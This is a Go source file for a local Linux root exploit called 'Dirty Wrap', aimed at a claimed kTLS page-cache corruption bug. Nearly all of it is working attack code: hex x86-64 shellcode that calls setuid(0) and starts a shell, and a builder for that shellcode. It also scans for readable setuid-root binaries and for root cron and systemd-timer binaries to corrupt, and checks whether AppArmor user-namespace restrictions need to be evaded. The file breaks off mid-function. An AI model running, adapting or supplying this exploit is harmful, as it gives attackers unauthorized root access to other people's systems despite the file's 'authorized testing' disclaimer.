//go:build linux

// Dirty Wrap - a page cache corruption bug in the Linux tls module.
// CVE-2026-145930: tls_sw_sendmsg_locked() trusts a stale sg.curr cursor after
// sk_msg_clone() grows the last ring element, so a following send() wraps the
// ring and overwrites page-cache pages that were spliced in read-only.
// Affected: Linux 4.20 (d829e9c4112b) .. 7.4-rc6; fixed by 80a141905909
// (stable 6.1.195, 6.6.165, 6.12.122, 6.18.68, 7.3.9, 7.4-rc6).
//
// Go port of DirtyWrap_hardened.py + self-cleaning payload, target discovery
// and shell discovery. Original Python: SPDX-License-Identifier: MIT,
// Copyright (c) 2026 Juan Agustin Niccolini.
//
// Hardened version:
//   * e_entry is translated to a file offset through the PT_LOAD program
//     headers (works for both ET_DYN/PIE and ET_EXEC/non-PIE layouts).
//   * ELF64 validation + short-read guards.
//   * page size comes from the kernel (os.Getpagesize()).
//   * e_machine (EM_X86_64) and host arch are validated.
//   * warns if the target lacks the setuid bit.
//
// Additions over the Python original:
//   * Target discovery (default -target auto): enumerates setuid-root ELF64
//     x86-64 binaries (preferred list: su, passwd, chsh, ..., plus a scan of
//     bin/sbin dirs and /usr/lib*, /usr/libexec), validates each, and tries
//     them in order; a candidate that fails (e.g. stall on a patched kernel)
//     is rolled back via FADV_DONTNEED and the next one is tried. -list prints
//     the candidates without exploiting.
//   * Self-cleaning shellcode (default): after setuid(0) it execs
//     <shell> -c "<cleanup>; exec <shell>", where <cleanup> evicts the target's
//     corrupted page-cache pages (dd iflag=nocache = posix_fadvise DONTNEED,
//     only that file, disk was never touched) and, if this run autoloaded them,
//     unloads bonding/tls. -no-clean restores the original 34-byte payload
//     (setuid(0); execve("/bin/sh", argv, NULL)).
//   * Shell discovery: /bin/sh, /usr/bin/sh, /bin/dash, /bin/bash, /bin/ash,
//     /bin/zsh, /bin/busybox (with `sh` applet) — no hardcoded /bin/sh
//     dependency in the clean payload. -shell PATH overrides.
//   * -restore: drop the page cache of the target (or of every discovered
//     setuid candidate with -target auto) without running the exploit.
//   * -max-stall N: give up on a candidate after N passes without progress
//     instead of spinning forever on a patched kernel.
//   * aa-exec -p rpm is only used when AppArmor actually restricts unprivileged
//     user namespaces (apparmor_restrict_unprivileged_userns=1); avoids the
//     audit "DENIED profile rpm" noise on distros without that profile.
//   * On failure after the overwrite started, the target's page cache is
//     evicted again and a restore hint is printed; SIGINT/SIGTERM also
//     triggers a best-effort restore.
//
// Build (static, single file):
//   GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags "-s -w" -o dirtywrap_hardened .
//
// Run as an unprivileged user. On success it exec()s the target (default: first
// suitable setuid-root binary, /bin/su first), which now begins with our
// shellcode and opens a root shell. For authorized testing only.
package main

import (
	"bytes"
	"compress/gzip"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"runtime"
	"strings"
	"sync/atomic"
	"syscall"
	"unsafe"
)

// --- Linux socket option / flag constants -----------------------------------
const (
	solTCP      = 6      // IPPROTO_TCP
	tcpULP      = 31     // attach a kernel upper-layer protocol
	solTLS      = 282    // setsockopt level for kTLS (linux/tls.h)
	tlsTX       = 1      // install the transmit-side crypto_info
	msgMore     = 0x8000 // "more data coming": hold the TLS record open
	msgDontwait = 0x40   // non-blocking recv
	spliceFMore = 4      // splice "more data coming": also holds the record open

	emX86_64    = 62 // e_machine value for x86-64 ELF images
	fadvDontNee = 4  // POSIX_FADV_DONTNEED
)

// AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
// cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes (iv/key/salt/seq).
var tlsCryptoInfo = append([]byte{0x03, 0x03, 0x33}, make([]byte, 37)...)

// Original 34-byte x86-64 shellcode: setuid(0) then execve("/bin/sh", argv, NULL),
// where argv/envp are taken from the target's initial stack (the exploit's
// syscall.Exec provides argv=[target] and the caller's environment).
var legacyPayload = mustHex(
	"31ff" + // xor edi, edi
		"6a69" + "58" + // push 0x69 ; pop rax   (__NR_setuid)
		"0f05" + // syscall               -> setuid(0)
		"31d2" + // xor edx, edx
		"52" + // push rdx              (string terminator)
		"48b82f62696e2f736800" + // movabs rax, "/bin/sh\0"
		"50" + // push rax
		"4889e7" + // mov rdi, rsp          (rdi = "/bin/sh")
		"52" + // push rdx              (argv NULL)
		"57" + // push rdi              (argv[0])
		"4889e6" + // mov rsi, rsp          (rsi = argv)
		"6a3b" + "58" + // push 0x3b ; pop rax   (__NR_execve)
		"0f05", // syscall               -> execve("/bin/sh", argv, NULL)
)

func mustHex(s string) []byte {
	b, err := hex.DecodeString(s)
	if err != nil {
		panic(err)
	}
	return b
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, format+"\n", a...)
	os.Exit(1)
}

// --- shellcode builder (self-cleaning payload) -------------------------------

// Register tables for r12..r15 (index 0..3).
var (
	pushReg   = [][]byte{{0x41, 0x54}, {0x41, 0x55}, {0x41, 0x56}, {0x41, 0x57}}             // push r12..r15
	movRegRsp = [][]byte{{0x49, 0x89, 0xE4}, {0x49, 0x89, 0xE5}, {0x49, 0x89, 0xE6}, {0x49, 0x89, 0xE7}} // mov r12..r15, rsp
	movToRdi  = [][]byte{{0x4C, 0x89, 0xE7}, {0x4C, 0x89, 0xEF}, {0x4C, 0x89, 0xF7}, {0x4C, 0x89, 0xFF}} // mov rdi, r12..r15
)

// emitPushImm64 appends: mov rbx, imm64 ; push rbx
func emitPushImm64(c []byte, w uint64) []byte {
	c = append(c, 0x48, 0xBB)
	for i := 0; i < 8; i++ {
		c = append(c, byte(w>>(8*i)))
	}
	return append(c, 0x53)
}

// pushString pushes the NUL-terminated string s onto the stack (8-byte words,
// last word first). On return rsp points at a copy of s. Clobbers rbx.
func pushString(c []byte, s string) []byte {
	data := append([]byte(s), 0)
	for len(data)%8 != 0 {
		data = append(data, 0)
	}
	for off := len(data) - 8; off >= 0; off -= 8 {
		c = emitPushImm64(c, binary.LittleEndian.Uint64(data[off:off+8]))
	}
	return c
}

// buildCleanPayload emits x86-64 shellcode:
//
//	setuid(0);
//	execve(shellPath, [shellPath, shellArgs..., cmd], NULL);
//
// e.g. shellPath="/bin/sh", shellArgs=["-c"] -> sh -c cmd
// or shellPath="/bin/busybox", shellArgs=["sh","-c"] -> busybox sh -c cmd.
// It is assembled at runtime so paths and cmd are embedded in the payload.
func buildCleanPayload(shellPath string, shellArgs []string, cmd string) []byte {
	if 1+len(shellArgs)+1 > 4 {
		panic("too many shell arguments for shellcode registers")
	}
	var c []byte
	// setuid(0)
	c = append(c, 0x31, 0xFF)       // xor edi, edi
	c = append(c, 0x6A, 0x69, 0x58) // push 0x69 ; pop rax   (__NR_setuid)
	c = append(c, 0x0F, 0x05)       // syscall               -> setuid(0)

	// Allocate argv strings: [shellPath, shellArgs..., cmd]; ptrs in r12..r15.
	ptrs := 0
	addPtr := func(s string) {
		c = pushString(c, s)
		c = append(c, movRegRsp[ptrs]...)
		ptrs++
	}
	addPtr(shellPath)
	for _, a := range shellArgs {
		addPtr(a)
	}
	addPtr(cmd)

	// Build argv array on the stack: push NULL, then pointers in reverse.
	c = append(c, 0x31, 0xC0) // xor eax, eax
	c = append(c, 0x50)       // push rax             (NULL terminator)
	for i := ptrs - 1; i >= 0; i-- {
		c = append(c, pushReg[i]...)
	}
	c = append(c, 0x48, 0x89, 0xE6)    // mov rsi, rsp          (rsi = argv)
	c = append(c, movToRdi[0]...)      // mov rdi, r12          (rdi = shellPath)
	c = append(c, 0x31, 0xD2)          // xor edx, edx          (envp = NULL)
	c = append(c, 0xB8, 0x3B, 0, 0, 0) // mov eax, 59           (__NR_execve)
	c = append(c, 0x0F, 0x05)          // syscall
	// execve failed: exit(1)
	c = append(c, 0x31, 0xFF)          // xor edi, edi
	c = append(c, 0xB8, 0x3C, 0, 0, 0) // mov eax, 60           (__NR_exit)
	c = append(c, 0x0F, 0x05)          // syscall
	return c
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func isExecutable(p string) bool {
	st, err := os.Stat(p)
	return err == nil && st.Mode().IsRegular() && st.Mode()&0111 != 0
}

func firstExecutable(cands ...string) string {
	for _, c := range cands {
		if isExecutable(c) {
			return c
		}
	}
	return ""
}

// shellCache remembers where busybox lives (if it does) for cleanup helpers.
func busyboxPath() string {
	return firstExecutable("/bin/busybox", "/usr/bin/busybox")
}

// findShell locates an executable shell to run both the cleanup command and the
// interactive root shell. Returns the path and the arguments that make it run
// `-c CMD` (["-c"] for regular shells, ["sh","-c"] for busybox).
func findShell(override string) (string, []string, error) {
	argsFor := func(p string) []string {
		if strings.Contains(filepath.Base(p), "busybox") {
			return []string{"sh", "-c"}
		}
		return []string{"-c"}
	}
	if override != "" {
		if !isExecutable(override) {
			return "", nil, fmt.Errorf("shell %s is not executable", override)
		}
		return override, argsFor(override), nil
	}
	cands := []string{
		"/bin/sh", "/usr/bin/sh",
		"/bin/dash", "/usr/bin/dash",
		"/bin/bash", "/usr/bin/bash",
		"/bin/ash", "/usr/bin/ash",
		"/bin/zsh", "/usr/bin/zsh",
		"/bin/busybox", "/usr/bin/busybox",
	}
	for _, p := range cands {
		if isExecutable(p) {
			return p, argsFor(p), nil
		}
	}
	return "", nil, fmt.Errorf("no usable shell found (tried %s); pass -shell PATH", strings.Join(cands, ", "))
}

// cleanupPart returns shell commands that:
//  1. evict ONLY the target's page-cache pages (dd iflag=nocache does
//     posix_fadvise(DONTNEED) after reading; disk copy is untouched);
//  2. rmmod the modules this run autoloaded (unload list, bonding first).
func cleanupPart(target string, unload []string) string {
	q := shellQuote(target)
	var restores []string
	for _, p := range []string{"/bin/dd", "/usr/bin/dd"} {
		if isExecutable(p) {
			restores = append(restores, p+" if="+q+" of=/dev/null iflag=nocache 2>/dev/null")
		}
	}
	if bb := busyboxPath(); bb != "" {
		restores = append(restores, bb+" dd if="+q+" of=/dev/null iflag=nocache 2>/dev/null")
	}
	if len(restores) == 0 {
		restores = append(restores, "dd if="+q+" of=/dev/null iflag=nocache 2>/dev/null")
	}
	var b strings.Builder
	b.WriteString(strings.Join(restores, " || "))
	if len(unload) > 0 {
		rm := firstExecutable("/sbin/rmmod", "/usr/sbin/rmmod", "/bin/rmmod", "/usr/bin/rmmod")
		bb := busyboxPath()
		for _, m := range unload {
			cmd := ""
			switch {
			case rm != "":
				cmd = rm + " " + m
			case bb != "":
				cmd = bb + " rmmod " + m
			default:
				cmd = "rmmod " + m
			}
			b.WriteString("; " + cmd + " 2>/dev/null")
		}
	}
	return b.String()
}

// buildCleanupCmd returns the command run by the root shell before the
// interactive one: cleanupPart + exec the interactive shell.
func buildCleanupCmd(target string, unload []string, shellPath string, shellArgs []string) string {
	var b strings.Builder
	b.WriteString(cleanupPart(target, unload))
	// Interactive root shell (busybox needs its applet name).
	if len(shellArgs) > 1 {
		b.WriteString("; exec " + shellPath + " " + shellArgs[0])
	} else {
		b.WriteString("; exec " + shellPath)
	}
	return b.String()
}

// buildCmdPayload returns the command for -cmd mode (non-interactive, used for
// setuid targets as well as for readable ELFs that root executes later, e.g.
// via a systemd timer): run the user's command as root, then restore the
// target's page cache and unload autoloaded modules. No interactive shell.
func buildCmdPayload(target string, unload []string, userCmd string) string {
	return "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; " +
		userCmd + "; " + cleanupPart(target, unload)
}

// --- environment / target discovery ------------------------------------------

// moduleLoaded reports whether a kernel module is currently loaded.
func moduleLoaded(name string) bool {
	data, err := os.ReadFile("/proc/modules")
	if err != nil {
		return false
	}
	prefix := name + " "
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, prefix) {
			return true
		}
	}
	return false
}

// usernsRestrictedByAppArmor reports whether Ubuntu-style AppArmor
// unprivileged-userns restriction is active (the only case where the
// original's `aa-exec -p rpm` trick is needed).
func usernsRestrictedByAppArmor() bool {
	b, err := os.ReadFile("/proc/sys/kernel/apparmor_restrict_unprivileged_userns")
	if err != nil {
		return false
	}
	return strings.TrimSpace(string(b)) == "1"
}

// preferredTargets are tried first, in this order.
var preferredTargets = []string{
	"/bin/su", "/usr/bin/su",
	"/usr/bin/passwd",
	"/usr/bin/chsh", "/usr/bin/chfn",
	"/usr/bin/newgrp", "/usr/bin/gpasswd",
	"/usr/bin/sudo", "/usr/bin/pkexec",
	"/bin/mount", "/usr/bin/mount",
	"/bin/umount", "/usr/bin/umount",
	"/usr/bin/fusermount3", "/usr/bin/fusermount",
	"/usr/lib/openssh/ssh-keysign",
	"/usr/lib/dbus-1.0/dbus-daemon-launch-helper",
	"/usr/libexec/polkit-agent-helper-1",
}

// isSetuidRoot: regular, owned by uid 0, setuid bit, world-executable.
func isSetuidRoot(p string) bool {
	st, err := os.Stat(p)
	if err != nil || !st.Mode().IsRegular() {
		return false
	}
	if st.Mode()&os.ModeSetuid == 0 || st.Mode()&0111 == 0 {
		return false
	}
	sys, ok := st.Sys().(*syscall.Stat_t)
	return ok && sys.Uid == 0
}

// isOtherReadable: the attacker runs unprivileged, and Dirty Wrap needs to open
// the target O_RDONLY to splice its page-cache pages. On hardened hosts setuid
// binaries are often execute-only (e.g. mode 4711), which makes them unusable.
func isOtherReadable(p string) bool {
	st, err := os.Stat(p)
	return err == nil && st.Mode()&0004 != 0
}

// discoverTargets enumerates READABLE setuid-root executables: the preferred
// list first, then every setuid-root file in the standard bin/sbin dirs and
// under /usr/lib, /usr/libexec, /usr/lib64 (a few levels deep). Symlinks are
// resolved and duplicates removed. The second return value counts setuid-root
// files that were skipped because this user cannot read them.
func discoverTargets() ([]string, int) {
	seen := make(map[string]bool)
	seenUnreadable := make(map[string]bool)
	unreadable := 0
	var out []string
	add := func(p string) {
		if !isSetuidRoot(p) {
			return
		}
		rp, err := filepath.EvalSymlinks(p)
		if err != nil {
			rp = p
		}
		if !isOtherReadable(rp) {
			if !seenUnreadable[rp] {
				seenUnreadable[rp] = true
				unreadable++
			}
			return
		}
		if seen[rp] {
			return
		}
		seen[rp] = true
		out = append(out, rp)
	}
	for _, p := range preferredTargets {
		add(p)
	}
	for _, d := range []string{"/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin", "/usr/local/sbin"} {
		ents, err := os.ReadDir(d)
		if err != nil {
			continue
		}
		for _, e := range ents {
			if !e.IsDir() {
				add(filepath.Join(d, e.Name()))
			}
		}
	}
	walked := make(map[string]bool)
	for _, root := range []string{"/usr/lib", "/usr/libexec", "/usr/lib64", "/opt", "/usr/local", "/srv"} {
		r, err := filepath.EvalSymlinks(root)
		if err != nil || walked[r] {
			continue
		}
		walked[r] = true
		_ = filepath.WalkDir(r, func(path string, d os.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if d.IsDir() {
				rel, rerr := filepath.Rel(r, path)
				if rerr == nil && strings.Count(rel, string(os.PathSeparator)) >= 4 {
					return filepath.SkipDir
				}
				return nil
			}
			if d.Type().IsRegular() {
				add(path)
			}
			return nil
		})
	}
	return out, unreadable
}

// --- scheduled (root-executed) target discovery ------------------------------

type schedTarget struct {
	path   string
	source string
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n-3] + "..."
}

// resolveCmdPath resolves an executable the way systemd does: if it contains a
// slash use it directly (resolving symlinks), otherwise search the fixed
// systemd search path.
func resolveCmdPath(cmd string) string {
	if strings.HasPrefix(cmd, "/") {
		if rp, err := filepath.EvalSymlinks(cmd); err == nil {
			return rp
		}
		return cmd
	}
	for _, d := range []string{"/usr/local/sbin", "/usr/local/bin", "/usr/sbin", "/usr/bin", "/sbin", "/bin"} {
		p := filepath.Join(d, cmd)
		if st, err := os.Stat(p); err == nil && st.Mode().IsRegular() {
			if rp, err := filepath.EvalSymlinks(p); err == nil {
				return rp
			}
			return p
		}
	}
	return ""
}

// firstCmdToken returns the first command word if it is an absolute path
// without shell metacharacters (skipping leading VAR=val env assignments).
// Cron lines like "test -x /usr/sbin/anacron || ..." or "[ -x foo ] && ..."
// must not be mistaken for the program "test" or "[".
func firstCmdToken(cmd string) string {
	for _, tok := range strings.Fields(cmd) {
		if strings.Contains(tok, "=") && !strings.HasPrefix(tok, "/") {
			continue
		}
		tok = strings.Trim(tok, `"'`)
		if !strings.HasPrefix(tok, "/") {
			return ""
		}
		if strings.ContainsAny(tok, ";|&<>()$`\\") {
			return ""
		}
		return tok
	}
	return ""
}

// isELFFile reports whether path starts with the ELF magic.
func isELFFile(path string) bool {
	f, err := os.Open(path)
	if err != nil {
		return false
	}
	defer f.Close()
	var h [4]byte
	if _, err := io.ReadFull(f, h[:]); err != nil {
		return false
	}
	return h == [4]byte{0x7f, 'E', 'L', 'F'}
}

func readLines(path string) []string {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	return strings.Split(string(data), "\n")
}

// splitUnitKV splits a systemd unit line "Key=Value" (returns ok=false for
// comments, blank lines and sections).
func splitUnitKV(line string) (key, val string, ok bool) {
	line = strings.TrimSpace(line)
	if line == "" || strings.HasPrefix(line, "#") || strings.HasPrefix(line, ";") || strings.HasPrefix(line, "[") {
		return "", "", false
	}
	i := strings.Index(line, "=")
	if i <= 0 {
		return "", "", false
	}
	return strings.TrimSpace(line[:i]), strings.TrimSpace(line[i+1:]), true
}

// systemdExecStart extracts the executable from an ExecStart= value, stripping
// systemd prefixes (- @ + ! :).
func systemdExecStart(v string) string {
	s := strings.TrimSpace(v)
	s = strings.TrimLeft(s, "-@+!:")
	s = strings.TrimSpace(s)
	if strings.HasPrefix(s, `"`) {
		if i := strings.Index(s[1:], `"`); i >= 0 {
			return s[1 : 1+i]
		}
	}
	if f := strings.Fields(s); len(f) > 0 {
		return f[0]
	}
	return ""
}

func findUnitFile(name string) string {
	for _, d := range []string{"/etc/systemd/system", "/lib/systemd/system", "/usr/lib/systemd/system"} {
		p := filepath.Join(d, name)
		if st, err := os.Stat(p); err == nil && st.Mode().IsRegular() {
			return p
		}
	}
	return ""
}

// systemctlTimerLines returns a map timer-unit-name -> raw "systemctl
// list-timers" line (used only as a schedule hint; empty if systemctl is not
// available).
func systemctlTimerLines() map[string]string {
	out := make(map[string]string)
	cmd := exec.Command("systemctl", "list-timers", "--all", "--no-pager")
	data, err := cmd.Output()
	if err != nil {
		return out
	}
	for _, line := range strings.Split(string(data), "\n") {
		f := strings.Fields(line)
		if len(f) == 0 {
			continue
		}
		for _, tok := range f {
			if strings.HasSuffix(tok, ".timer") {
				if _, seen := out[tok]; !seen {
					out[tok] = strings.Join(f, " ")
				}
				break
			}
		}
	}
	return out
}

// discoverScheduledTargets finds readable ELF files that root executes
// periodically: cron (/etc/crontab, /etc/cron.d/*, root crontabs,
// /etc/anacrontab, /etc/cron.{hourly,daily,weekly,monthly}) and systemd timers
// (*.timer -> unit .service -> ExecStart=).
func discoverScheduledTargets() []schedTarget {
	seen := make(map[string]bool)
	var out []schedTarget
	add := func(cmdTok, source string) {
		if cmdTok == "" {
			return
		}
		p := resolveCmdPath(cmdTok)
		if p == "" {
			return
		}
		st, err := os.Stat(p)
		if err != nil || !st.Mode().IsRegular() || st.Mode()&0111 == 0 {
			return
		}
		if !isOtherReadable(p) || seen[p] || !isELFFile(p) {
			return
		}
		seen[p] = true
		out = append(out, schedTarget{path: p, source: source})
	}

	// 1) cron files with a user column: /etc/crontab and /etc/cron.d/*
	cronUserFiles := []string{"/etc/crontab"}
	if m, err := filepath.Glob("/etc/cron.d/*"); err == nil {
		cronUserFiles = append(cronUserFiles, m...)
	}
	for _, f := range cronUserFiles {
		for _, line := range readLines(f) {
			fields := strings.Fields(line)
			if len(fields) == 0 || strings.HasPrefix(fields[0], "#") || strings.Contains(fields[0], "=") {
				continue
			}
			var user, cmd string
			if strings.HasPrefix(fields[0], "@") {
				if len(fields) < 3 {
					continue
				}
				user = fields[1]
				cmd = strings.Join(fields[2:], " ")
			} else {
				if len(fields) < 7 {
					continue
				}
				user = fields[5]
				cmd = strings.Join(fields[6:], " ")
			}
			if user != "root" {
				continue
			}
			add(firstCmdToken(cmd), "cron "+f+": "+cmd)
		}
	}

	// 2) root user crontabs (usually not readable for non-root)
	for _, f := range []string{"/var/spool/cron/crontabs/root", "/var/spool/cron/root"} {
		for _, line := range readLines(f) {
			fields := strings.Fields(line)
			if len(fields) == 0 || strings.HasPrefix(fields[0], "#") || strings.Contains(fields[0], "=") {
				continue
			}
			var cmd string
			if strings.HasPrefix(fields[0], "@") {
				if len(fields) < 2 {
					continue
				}
				cmd = strings.Join(fields[1:], " ")
			} else {
				if len(fields) < 6 {
					continue
				}
				cmd = strings.Join(fields[5:], " ")
			}
			add(firstCmdToken(cmd), "cron "+f+": "+cmd)
		}
	}

	// 3) anacrontab: period delay job-id command
	for _, line := range readLines("/etc/anacrontab") {
		fields := strings.Fields(line)
		if len(fields) < 4 || strings.HasPrefix(fields[0], "#") || strings.Contains(fields[0], "=") {
			continue
		}
		cmd := strings.Join(fields[3:], " ")
		add(firstCmdToken(cmd), "anacron /etc/anacrontab: "+cmd)
	}

	// 4) run-parts dirs
	for _, d := range []string{"/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly"} {
		ents, err := os.ReadDir(d)
		if err != nil {
			continue
		}
		for _, e := range ents {
			if e.IsDir() || strings.Contains(e.Name(), ".") {
				continue
			}
			add(filepath.Join(d, e.Name()), "run-parts "+d)
		}
	}

	// 5) systemd timers
	timerLines := systemctlTimerLines()
	for _, dir := range []string{"/etc/systemd/system", "/lib/systemd/system", "/usr/lib/systemd/system"} {
		ents, err := os.ReadDir(dir)
		if err != nil {
			continue
		}
		for _, e := range ents {
			if e.IsDir() || !strings.HasSuffix(e.Name(), ".timer") {
				continue
			}
			svc := ""
			for _, line := range readLines(filepath.Join(dir, e.Name())) {
				if k, v, ok := splitUnitKV(line); ok && k == "Unit" {
					svc = v
					break
				}
			}
			if svc == "" {
				svc = strings.TrimSuffix(e.Name(), ".timer") + ".service"
			}
			svcFile := findUnitFile(svc)
			if svcFile == "" {
				continue
			}
			hint := ""
			if l, ok := timerLines[e.Name()]; ok {
				hint = " [" + truncate(l, 80) + "]"
			}
			for _, line := range readLines(svcFile) {
				if k, v, ok := splitUnitKV(line); ok && k == "ExecStart" {
					add(systemdExecStart(v), "systemd timer "+e.Name()+hint+" -> "+svc)
				}
			}
		}
	}
	return out
}

// --- raw syscall wrappers ----------------------------------------------------

// spliceRaw(fdIn, fdOut, n, flags) with NULL offsets (uses the file offsets).
// Return values are intentionally ignored, like the Python ctypes calls.
func spliceRaw(fdIn, fdOut, n, flags int) {
	_, _, _ = syscall.Syscall6(syscall.SYS_SPLICE,
		uintptr(fdIn), 0, uintptr(fdOut), 0, uintptr(n), uintptr(flags))
}

func vmspliceRaw(fd int, iov *syscall.Iovec, nr, flags int) {
	_, _, _ = syscall.Syscall6(syscall.SYS_VMSPLICE,
		uintptr(fd), uintptr(unsafe.Pointer(iov)), uintptr(nr), uintptr(flags), 0, 0)
}

func setsockoptBytes(fd, level, opt int, val []byte) error {
	_, _, e := syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(fd), uintptr(level), uintptr(opt),
		uintptr(unsafe.Pointer(&val[0])), uintptr(len(val)), 0)
	if e != 0 {
		return e
	}
	return nil
}

func sendBytes(fd int, b []byte, flags int) error {
	if len(b) == 0 {
		return nil
	}
	return syscall.Sendto(fd, b, flags, nil)
}

func fadviseDontNeed(fd int) error {
	_, _, e := syscall.Syscall6(syscall.SYS_FADVISE64,
		uintptr(fd), 0, 0, fadvDontNee, 0, 0)
	if e != 0 {
		return e
	}
	return nil
}

// newLoopbackSocket: bind 127.0.0.1:0, then connect to ourselves.
func newLoopbackSocket() int {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM|syscall.SOCK_CLOEXEC, 0)
	if err != nil {
		die("[!] socket: %v", err)
	}
	if err := syscall.Bind(fd, &syscall.SockaddrInet4{Addr: [4]byte{127, 0, 0, 1}}); err != nil {
		die("[!] bind: %v", err)
	}
	sa, err := syscall.Getsockname(fd)
	if err != nil {
		die("[!] getsockname: %v", err)
	}
	if err := syscall.Connect(fd, sa); err != nil {
		die("[!] connect: %v", err)
	}
	return fd
}

// --- ELF handling ------------------------------------------------------------

func pread(f *os.File, size int, off int64) []byte {
	b := make([]byte, size)
	n, _ := f.ReadAt(b, off)
	return b[:n]
}

type elfInfo struct {
	path     string
	eEntry   uint64
	entryOff int64
	fsize    int64
}

// validateTarget opens `path`, validates it as a little-endian ELF64 x86-64
// image, and translates e_entry into a file offset through the PT_LOAD program
// headers. Returns a descriptive error instead of exiting, so it can be used
// both for an explicit -target and for scanning candidates.
func validateTarget(path string, payloadLen int) (elfInfo, error) {
	f, err := os.Open(path)
	if err != nil {
		if os.IsPermission(err) {
			return elfInfo{}, fmt.Errorf("cannot open %s: %v (target must be readable by this user; "+
				"CVE-2026-145930 needs open(O_RDONLY) - setuid binaries are often execute-only, e.g. 4711)", path, err)
		}
		return elfInfo{}, fmt.Errorf("cannot open %s: %v", path, err)
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return elfInfo{}, fmt.Errorf("cannot stat %s: %v", path, err)
	}
	fsize := st.Size()

	hdr := pread(f, 64, 0)
	if len(hdr) < 64 || !bytes.Equal(hdr[:4], []byte("\x7fELF")) {
		first := hdr
		if len(first) > 32 {
			first = first[:32]
		}
		return elfInfo{}, fmt.Errorf("%s is not an ELF file (first bytes: %q). "+
			"Point DIRTYWRAP_TARGET at a setuid-root ELF64 binary.", path, first)
	}
	if hdr[4] != 2 { // ELFCLASS64
		return elfInfo{}, fmt.Errorf("%s is not a 64-bit ELF (EI_CLASS=%d); "+
			"the embedded shellcode is x86-64 only.", path, hdr[4])
	}
	if hdr[5] != 1 { // ELFDATA2LSB
		return elfInfo{}, fmt.Errorf("%s is not little-endian (EI_DATA=%d).", path, hdr[5])
	}
	eMachine := binary.LittleEndian.Uint16(hdr[18:20])
	if eMachine != emX86_64 {
		return elfInfo{}, fmt.Errorf("%s: e_machine=%d, expected EM_X86_64 (%d); "+
			"the embedded shellcode is x86-64 only.", path, eMachine, emX86_64)
	}

	eEntry := binary.LittleEndian.Uint64(hdr[24:32])
	ePhoff := binary.LittleEndian.Uint64(hdr[32:40])
	eShoff := binary.LittleEndian.Uint64(hdr[40:48])
	ePhentsize := binary.LittleEndian.Uint16(hdr[54:56])
	ePhnum := uint64(binary.LittleEndian.Uint16(hdr[56:58]))
	eShentsize := binary.LittleEndian.Uint16(hdr[58:60])

	// Extended numbering: real phnum lives in sh_info of section header 0.
	if ePhnum == 0xFFFF {
		if eShoff == 0 || eShentsize == 0 {
			return elfInfo{}, fmt.Errorf("%s: PN_XNUM but no section header table", path)
		}
		sh0 := pread(f, int(eShentsize), int64(eShoff))
		if len(sh0) < 64 {
			return elfInfo{}, fmt.Errorf("%s: short read on section header 0 (PN_XNUM)", path)
		}
		ePhnum = uint64(binary.LittleEndian.Uint32(sh0[44:48]))
	}

	entryOff := int64(-1)
	for i := uint64(0); i < ePhnum; i++ {
		ph := pread(f, int(ePhentsize), int64(ePhoff+i*uint64(ePhentsize)))
		if len(ph) < 56 {
			break
		}
		pType := binary.LittleEndian.Uint32(ph[0:4])
		pOffset := binary.LittleEndian.Uint64(ph[8:16])
		pVaddr := binary.LittleEndian.Uint64(ph[16:24])
		pFilesz := binary.LittleEndian.Uint64(ph[32:40])
		if pType == 1 && pVaddr <= eEntry && eEntry < pVaddr+pFilesz { // PT_LOAD
			entryOff = int64(eEntry - pVaddr + pOffset)
			break
		}
	}

	if entryOff < 0 {
		return elfInfo{}, fmt.Errorf("e_entry=%#x is not covered by any PT_LOAD segment", eEntry)
	}
	if entryOff+int64(payloadLen) > fsize {
		return elfInfo{}, fmt.Errorf("payload at file offset %#x overruns file (size %d)", entryOff, fsize)
	}
	return elfInfo{path: path, eEntry: eEntry, entryOff: entryOff, fsize: fsize}, nil
}

// firstWrongByte: index of the first payload byte not yet written, -1 once fully
// written, -2 if the read came back short (should not happen after the ELF checks).
func firstWrongByte(f *os.File, entryOff int64, pay []byte) int {
	cur := pread(f, len(pay), entryOff)
	if len(cur) < len(pay) {
		return -2
	}
	for i := range pay {
		if cur[i] != pay[i] {
			return i
		}
	}
	return -1
}

// --- exploit attempt for one target ------------------------------------------

// ktlsBlockHint explains why the tls module could not be autoloaded, based on
// readable kernel config (/proc/config.gz) and sysctls, or returns "".
func ktlsBlockHint() string {
	var hints []string
	if b, err := os.ReadFile("/proc/sys/kernel/modules_disabled"); err == nil {
		if v := strings.TrimSpace(string(b)); v != "" && v != "0" {
			hints = append(hints, "kernel.modules_disabled="+v)
		}
	}
	if b, err := os.ReadFile("/proc/sys/user/max_user_namespaces"); err == nil {
		if strings.TrimSpace(string(b)) == "0" {
			hints = append(hints, "user namespaces disabled (user.max_user_namespaces=0): the unshare+bond fallback cannot run")
		}
	}
	if b, err := os.ReadFile("/proc/sys/kernel/unprivileged_userns_clone"); err == nil {
		if strings.TrimSpace(string(b)) == "0" {
			hints = append(hints, "kernel.unprivileged_userns_clone=0")
		}
	}
	if f, err := os.Open("/proc/config.gz"); err == nil {
		defer f.Close()
		if zr, err := gzip.NewReader(f); err == nil {
			data, _ := io.ReadAll(zr)
			_ = zr.Close()
			s := string(data)
			if strings.Contains(s, `CONFIG_STATIC_USERMODEHELPER_PATH=""`) {
				hints = append(hints, `CONFIG_STATIC_USERMODEHELPER_PATH="" (kernel spawns no usermode helpers: modprobe/request_module is disabled)`)
			} else if strings.Contains(s, "CONFIG_STATIC_USERMODEHELPER=y") {
